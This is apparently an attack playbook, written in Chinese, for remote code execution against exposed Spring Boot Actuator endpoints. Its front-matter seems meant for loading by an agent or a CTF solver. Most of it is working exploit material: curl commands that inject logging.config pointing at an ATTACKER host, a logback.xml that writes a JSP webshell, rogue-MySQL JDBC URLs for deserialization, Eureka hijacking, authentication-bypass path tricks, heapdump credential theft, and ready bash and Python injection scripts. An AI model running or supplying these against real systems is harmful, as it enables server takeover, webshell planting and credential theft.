---
title: Spring Boot Actuator env 属性注入 RCE
categories: ["web"]
topics: ["Actuator /env 写属性", "PropertySource 注入", "logging.config 落地", "spring.cloud.refresh 前提"]
signals: ["/actuator/env", "/actuator/refresh", "logging.config", "spring.datasource.driver-class-name", "eureka.client.service-url"]
load_when: 目标暴露 Spring Boot Actuator 且 /env 可 POST、存在 /refresh 或 classpath 含 spring-cloud-context 时
---

# Spring Boot Actuator env 属性注入 RCE

> **适用版本**：Spring Boot 1.5.x（端点无 `/actuator` 前缀，`endpoints.*.enabled` 控制）／2.x（`/actuator` 前缀 + `management.endpoints.web.exposure.include`）／3.x（同 2.x 结构，`EnvironmentManager` 仍在 spring-cloud-commons 中，但 `spring.main.*` 与部分 `logging.*` 已被 Binder 校验收窄，可用性需实测）
> **最后更新**：2026-12-06
> **覆盖**：`POST /actuator/env` 写入 PropertySource、`POST /actuator/refresh` 触发 rebind，以及 `logging.config`／`spring.datasource.driver-class-name`／`spring.main.sources`／`eureka.client.service-url` 四条落地链，含独立管理端口与版本差异
> **参考**：Spring Boot Actuator 官方 reference、Spring Cloud Commons `EnvironmentManager`、公开 Actuator `/env` 未授权利用分析

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问 `/actuator` 返回 HAL 结构 `{"_links":{"self":...,"env":...,"heapdump":...}}`，或 Boot 1.x 的 `{"links":[...]}`；若 `env` 的 `_links` 中带 `env` 自链接，说明该端点注册了写操作，30 秒即可定性。

5 分钟命令清单：

```bash
# 1) 端点清单（2.x / 3.x）
curl -s -m 5 http://T:8080/actuator | jq -r '._links | keys[]'
# 2) 1.x 端点清单（无 /actuator 前缀）
curl -s -m 5 http://T:8080/env | head -c 400
# 3) 判断 /env 是否可写：405 即为只读
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://T:8080/actuator/env \
  -H 'Content-Type: application/json' -d '{"name":"p.k","value":"p.v"}'
# 4) 判断 /refresh 是否存在（spring-cloud-context 是否在 classpath）
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://T:8080/actuator/refresh
# 5) 探测独立管理端口 / base-path
for p in 8080 8081 8088 9090 8888; do
  curl -s -m 2 -o /dev/null -w "$p %{http_code}\n" http://T:$p/actuator/env
done
# 6) 版本指纹：info / error 页 / 依赖泄漏
curl -s -m 5 http://T:8080/actuator/info; curl -s -m 5 http://T:8080/error
```

| 现象 | 推断 |
| --- | --- |
| `/actuator` 含 `env` 且 POST 返回 204 | `EnvironmentManager` 在场，写链路可用 |
| POST `/actuator/env` 返回 405 | 无 spring-cloud-context，或端点只读注册 |
| `/actuator/refresh` 404 | 无 spring-cloud-context，注入值不会 rebind，只能等重启 |
| 只有 `/env` 没有 `/actuator` 前缀 | Boot 1.5.x，`logging.config` 影响面更大 |
| `env` 回显里存在 `spring.cloud.bootstrap.location` | 可直做远程 yaml 加载链 |
| 管理端口 8081 独立且无鉴权 | 业务口被 WAF 拦时改打管理口 |
| `/actuator/env` 返回 401 | 有 Spring Security，先找 `management.endpoints` 白名单绕过 |

## 核心知识点

### 1. 谁提供了 `/env` 的写能力

- Actuator 本体只负责把 `ConfigurableEnvironment` 序列化输出；能 `POST` 写入的是 Spring Cloud 的 `org.springframework.cloud.context.environment.EnvironmentManager`（3.x 同包名，依赖 jakarta 改造）。
- `EnvironmentManager.setProperty(key, value)` 会新建一个名为 `manager` 的 `MapPropertySource` 并 `addFirst`，因此注入值**优先级最高**，压过 `application.yml`、`application.properties`、甚至 `application-{profile}.properties`。
- 没有 spring-cloud-context 时：`POST /actuator/env` 返回 405，`/actuator/refresh` 也不存在；此时只剩"找重启机会"这一条路。
- Boot 1.5.x 的 `/env` 一般只读（`EnvironmentEndpoint` 无写操作），写面来自 spring-cloud 的 bootstrap 上下文。**此点需按目标实际依赖核实**。

### 2. `POST /env` 的报文语义

```json
{"name":"logging.config","value":"http://ATTACKER/logback.xml"}
```

- 单键写入；键名支持 kebab-case 与 camelCase（`spring.datasource.driver-class-name` / `driverClassName`），实际生效取决于 Binder 的 relaxed binding。
- 回显会被 `SanitizingFunction` 打码成 `******`，但**写入的是原值**，不要被回显误导；用 `/actuator/env/<key>` 单独取也可能被打码，需靠副作用验证。
- 删除/恢复：`EnvironmentManager` 无 delete 语义，只能重启回滚；测试时勿污染生产。
- 部分键被 `spring.main.*` 的 `SpringApplication` 校验拒绝（Boot 2.4+ 对 `spring.main.*` 提前绑定），`spring.main.sources` 在 2.4+ 往往写不进去。

### 3. `/refresh` 的 rebind 语义与前提

- `GET/POST /actuator/refresh` → `RefreshEvent` → `ContextRefresher.refresh()` → 重建 `@ConfigurationProperties` 并发布 `EnvironmentChangeEvent`。
- 前提三件套：classpath 有 `spring-cloud-context`；端点被 `management.endpoints.web.exposure.include` 包含（Boot 2.x 默认只有 `health`、`info`）；未被 Spring Security 拦。
- 只有被 `@ConfigurationProperties` 托管的属性会 rebind；`System.getProperty`、`@Value` 已注入的字段不会变。
- `logging.config`、`spring.datasource.*`（Hikari/Druid 均为 `@ConfigurationProperties`）在 rebind 范围内；`spring.main.sources` 只在 `SpringApplication.run` 阶段读取，**refresh 无效，必须重启**（需实测目标是否可重启）。
- 触发顺序有坑：先写值再 refresh；若先 refresh 再写值，需再 refresh 一次。

### 4. 四条落地链的代价排序

| 落地链 | 前提 | 生效方式 | 可靠性 |
| --- | --- | --- | --- |
| `logging.config` → 远程 logback.xml | 目标可外连、日志系统支持重载 | `/refresh` 或重启 | 中（Boot 1.x 更稳，2.x 依赖 `LoggingSystem` 重载时机，需实测） |
| `spring.datasource.driver-class-name` | 恶意类已在 classpath（上传/依赖） | 数据源重建时 `Class.forName` | 低（缺类直接 `ClassNotFoundException`） |
| `spring.main.sources` | 可重启 | 启动时加载额外 `@Configuration` | 低（2.4+ 校验拒绝，需重启） |
| `eureka.client.service-url.defaultZone` | 自建 Eureka、可外连 | 服务发现劫持 / SSRF | 低（RCE 需下游 gadget，仅推测） |

- `logging.config` 之所以排第一：logback 配置是**图灵完备的攻击面**（`<insertFromJNDI>`、`<receiver>`、`<socket>`、自定义 `<appender>` 类），且失败时只丢日志不崩进程，可反复试。
- `spring.datasource.driver-class-name` 的真正价值不是 RCE，而是**改指向自建 MySQL/H2**，让目标回连并交换恶意反序列化/`LOAD DATA LOCAL`，属于"改造利用面"而非独立落地点。
- `spring.main.sources` 需要写一个可被加载的 `@Configuration` 类，通常要求能写 classpath（上传 jar）或写 `file:` 目录，纯远程场景基本不成立。
- `eureka.client.service-url.defaultZone` 常作为 SSRF 跳板（打内网 Eureka/Consul），不要把它当 RCE 主链。

### 5. 独立管理端口与路径矩阵

- `management.server.port=8081`：端点不在业务端口，必须单独探测 8081；`management.server.address=127.0.0.1` 时只能从本机打（找 SSRF）。
- `management.endpoints.web.base-path=/manage`：端点变成 `/manage/env`（默认 `/actuator`）。
- `server.servlet.context-path=/app`：端点变 `/app/actuator/env`；Boot 1.x 为 `/app/env`。
- 反向代理常只转发 `/api/`，管理端口即便裸奔也可能被 nginx 拒 → 优先试直连 `IP:port`，再试 `Host` 头伪造 `localhost`。

## 攻击链与解题流程

### Step 1：端点探测与版本指纹

**目的**：确认 `/env` 存在、可写，`/refresh` 是否可用，锁定 Boot 大版本。
**命令**：

```bash
curl -s -m 5 http://T:8080/actuator | jq -r '._links | keys[]' | sort
curl -s -m 5 http://T:8080/actuator/env | jq '.propertySources[].name' 
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://T:8080/actuator/env \
  -H 'Content-Type: application/json' -d '{"name":"x","value":"y"}'
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://T:8080/actuator/refresh
```

**前提**：网络可达；无鉴权或已绕过。
**失败分支**：405 → 无写能力，转 Step 2 找其他注入面；401/403 → 找 Security 白名单（`/actuator/health` 常放行，尝试路径混淆 `/actuator/health/../env`、`;jsessionid=`）；404 → 换端口、换 base-path、加 context-path。

### Step 2：确认 rebind 通道

**目的**：判断注入值能否不重启生效。
**命令**：

```bash
# 写入一个可观测的键，再 refresh，再看是否变化
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"management.endpoint.health.show-details","value":"always"}'
curl -s -X POST http://T:8080/actuator/refresh -w '\n%{http_code}\n'
curl -s http://T:8080/actuator/health | jq .
```

**前提**：`/refresh` 存在；目标属性由 `@ConfigurationProperties` 托管。
**失败分支**：refresh 404/405 → 无 spring-cloud-context，只能赌重启；refresh 200 但属性未变 → 该键不在 rebind 范围（如 `spring.main.*`），或 `spring.cloud.refresh.enabled=false`（Boot 2.4+ 有 `spring.cloud.refresh.never-refreshable` 黑名单）。

### Step 3：`logging.config` 落地恶意 logback.xml

**目的**：让目标拉取并解析攻击者控制的 logback 配置，落地 webshell 或触发 JNDI。
**命令**：

```bash
# 攻击侧：写 logback.xml 并起 HTTP 服务
mkdir -p /srv/x && cat > /srv/x/logback.xml <<'XML'
<configuration>
  <appender name="W" class="ch.qos.logback.core.FileAppender">
    <file>/opt/tomcat/webapps/ROOT/shell.jsp</file>
    <encoder><pattern>&lt;% out.println("PWN"); %&gt;</pattern></encoder>
  </appender>
  <root level="INFO"><appender-ref ref="W"/></root>
</configuration>
XML
python3 -m http.server 8000 --directory /srv/x

# 目标侧：注入 + 触发
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"logging.config","value":"http://ATTACKER:8000/logback.xml"}'
curl -s -X POST http://T:8080/actuator/refresh
```

**前提**：目标能外连 ATTACKER:8000；日志系统会在 refresh 后重新 `configure`（Boot 1.x 更可能，2.x/3.x 需实测）。
**失败分支**：refresh 后无回连 → logging 未重载，改走重启或换 `spring.cloud.bootstrap.location`；拉到了但没写文件 → 目标进程对 `/opt/tomcat/webapps` 无写权限（看 `ps -ef` 用户名）；JNDI 版本被禁 → logback ≥ 1.2.9 默认禁 `insertFromJNDI`（需核实具体阈值）。

### Step 4：`spring.datasource` 与 `spring.main.sources` 链

**目的**：在无法重载日志时，改造数据源或启动类加载路径。
**命令**：

```bash
# a) 指向恶意 MySQL：让目标回连，配合 rogue-mysql-server 读取文件/反序列化
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"spring.datasource.url","value":"jdbc:mysql://ATTACKER:3306/test?autoDeserialize=true&queryInterceptors=..."}'
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"spring.datasource.hikari.jdbc-url","value":"jdbc:mysql://ATTACKER:3306/test"}'
curl -s -X POST http://T:8080/actuator/refresh

# b) 追加启动源（需重启）
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"spring.main.sources","value":"http://ATTACKER:8000/Evil.java"}'
```

**前提**：a）连接池在 rebind 后重建（Hikari 对 `jdbcUrl` 变化敏感）；b）目标可重启且 `spring.main.sources` 未被校验拒绝。
**失败分支**：`Cannot load driver class` → 缺驱动；连接池未重建（复用旧 `DataSource`）→ 需触发 `/actuator/restart` 或进程重启；`spring.main.sources` 报 `Invalid value` → 2.4+ 提前绑定，放弃，改打 `eureka`。

### Step 5：`eureka.client.service-url` 劫持与验证收尾

**目的**：把服务发现指向自建 Eureka，拿到下游 RPC/HTTP 调用面，或做 SSRF 探测内网。
**命令**：

```bash
curl -s -X POST http://T:8080/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"eureka.client.service-url.defaultZone","value":"http://ATTACKER:8761/eureka/"}'
curl -s -X POST http://T:8080/actuator/refresh
# 观察 ATTACKER 侧是否收到 /eureka/apps 注册请求
```

**前提**：目标为 Spring Cloud Netflix 技术栈，`@EnableDiscoveryClient` 生效。
**失败分支**：refresh 后无注册请求 → `eureka.client.enabled=false` 或已被 `@RefreshScope` 隔离；收到请求但无 RCE → 说明只到 SSRF/发现劫持层，转"投毒实例元数据 → 下游 Feign 反序列化"路线（仅推测，需实测）。

## 常见变体与绕过

- **1.x 无前缀**：`/env`、`/refresh`、`/heapdump`、`/logfile` 全在根路径，扫描字典要同时备两套。
- **`spring.cloud.bootstrap.location` 链**：写该键后 `/refresh` 会重载 bootstrap 上下文并远程拉 yaml，等价于一次完整的配置注入，常作为 `logging.config` 失败后的替代（需实测版本支持）。
- **`/actuator/env/{key}` 精确读写**：部分网关只拦 `/env` 的 POST，不拦带路径的 GET，配合 `?` 参数可读敏感键（如 `spring.datasource.password`）。
- **路径混淆绕过 Security**：`/actuator/env/..;/env`、`/actuator//env`、`/%61ctuator/env`、`/actuator/env%3f`、大小写 `Actuator`。
- **管理端口 Host 绕过**：`management.server.address` 限制时，加 `Host: localhost` 或 `Host: 127.0.0.1:8081` 常有奇效。
- **Shiro/自研鉴权**：看 `Cookie: rememberMe=` 反序列化、`X-Forwarded-For: 127.0.0.1` 白名单绕过。
- **`spring.cloud.refresh.enabled` 关闭**：Boot 2.4+ 可整体禁 refresh，此时 `/refresh` 返回 200 但无动作，需换重启路线。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 / 说明 |
| --- | --- |
| curl ≥ 7.68 | `--data-binary`、`-w` 取状态码 |
| jq ≥ 1.6 | 解析 HAL `_links` |
| python3 ≥ 3.8 | 起 HTTP 服务、批量注入 |
| Spring Boot | 1.5.x / 2.x / 3.x 三套路径字典 |
| logback | 1.2.x 支持 `insertFromJNDI`；1.3+ 行为变更需核实 |

### 模板一：批量探测 + 注入

```bash
#!/usr/bin/env bash
# usage: ./env_rce.sh http://T:8080
B=${1:-http://127.0.0.1:8080}
probe() { curl -s -m 4 -o /dev/null -w '%{http_code}' "$@"; }
echo "[*] actuator: $(probe $B/actuator)"
echo "[*] env POST: $(probe -X POST $B/actuator/env -H 'Content-Type: application/json' -d '{"name":"a","value":"b"}')"
echo "[*] refresh:  $(probe -X POST $B/actuator/refresh)"
curl -s -m 4 $B/actuator/env | jq -r '.propertySources[].name' 2>/dev/null
```

### 模板二：Python 注入 + 自检

```python
#!/usr/bin/env python3
import json, sys, urllib.request

def post(url, body):
    req = urllib.request.Request(url, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=6) as r:
            return r.status, r.read()[:200]
    except Exception as e:
        return "ERR", str(e)

base = sys.argv[1].rstrip("/")
for k, v in [("logging.config", "http://ATTACKER:8000/logback.xml"),
             ("eureka.client.service-url.defaultZone", "http://ATTACKER:8761/eureka/")]:
    print(k, post(base + "/actuator/env", {"name": k, "value": v}))
print("refresh", post(base + "/actuator/refresh", {}))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把回显 `******` 当成没写进去 | 以为注入失败而放弃 | 看副作用：目标是否回连 HTTP/MySQL，日志是否出现新 appender |
| 先 refresh 后写值 | refresh 返回 200 但无变化 | 重排顺序：先 POST env，再 POST refresh |
| 用 `@Value` 注入的属性验证 | 属性写了但行为不变 | 只挑 `@ConfigurationProperties` 托管的键（`spring.datasource.*`、`logging.*`） |
| 忽略管理端口 | 业务口 404 就判无 Actuator | 扫 8081/9090 等，并试 `Host: localhost` |
| 忘记 1.x 无前缀 | 字典只含 `/actuator/env` | 同时打 `/env`、`/refresh`、`/heapdump` |
| 直接上 `spring.main.sources` | 报 `Invalid value` 或需重启 | 先把可"热生效"的链试完，再评估重启可行性 |
| 打码误判密码 | 读到 `******` 就以为拿不到 | 用 `/actuator/env/spring.datasource.password`，部分版本未打码 |

## 进阶方向

- 结合 `/actuator/heapdump` 直接从堆里取回未打码的 `spring.datasource.password`，补全"注入 + 取凭据"闭环。
- 研究 Boot 2.4+ 的 `spring.cloud.refresh.never-refreshable` 默认黑名单，确认哪些键仍可 rebind（不少公开链在 2.4 后失效）。
- `spring.config.import` 与 `spring.cloud.bootstrap.location` 在新版本的等价性，判断远程配置拉取的边界条件。
- 把"属性注入"用于攻击内网：`spring.datasource.url` 改造为 SSRF 探针（JDBC 探活、报错回显），比盲打 RCE 更稳。
- 观察 `EnvironmentChangeEvent` 监听者，找第三方组件（Nacos/Apollo/Sentinel）在 rebind 时触发的副作用。

## 参考来源

1. Spring Boot Actuator Endpoints — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
2. Spring Boot 2.0 Actuator 迁移指南 — https://github.com/spring-projects/spring-boot/wiki/Spring-Boot-2.0-Migration-Guide（访问于 2026-12-06）
3. Spring Cloud Commons Reference — https://docs.spring.io/spring-cloud-commons/reference/（访问于 2026-12-06）
4. Spring Cloud Context: Refresh Scope — https://docs.spring.io/spring-cloud-commons/reference/spring-cloud-commons/refresh.html（访问于 2026-12-06）
5. Spring Framework PropertySource / Environment 抽象 — https://docs.spring.io/spring-framework/reference/core/beans/environment.html（访问于 2026-12-06）
6. Logback 配置参考（appender / JNDI） — https://logback.qos.ch/manual/configuration.html（访问于 2026-12-06）
7. CVE-2021-42550 Logback 配置加载 — https://nvd.nist.gov/vuln/detail/CVE-2021-42550（访问于 2026-12-06）
8. HikariCP 配置项说明 — https://github.com/brettwooldridge/HikariCP（访问于 2026-12-06）
9. OWASP: 未授权访问的 Actuator 风险 — https://owasp.org/www-project-top-ten/（访问于 2026-12-06）
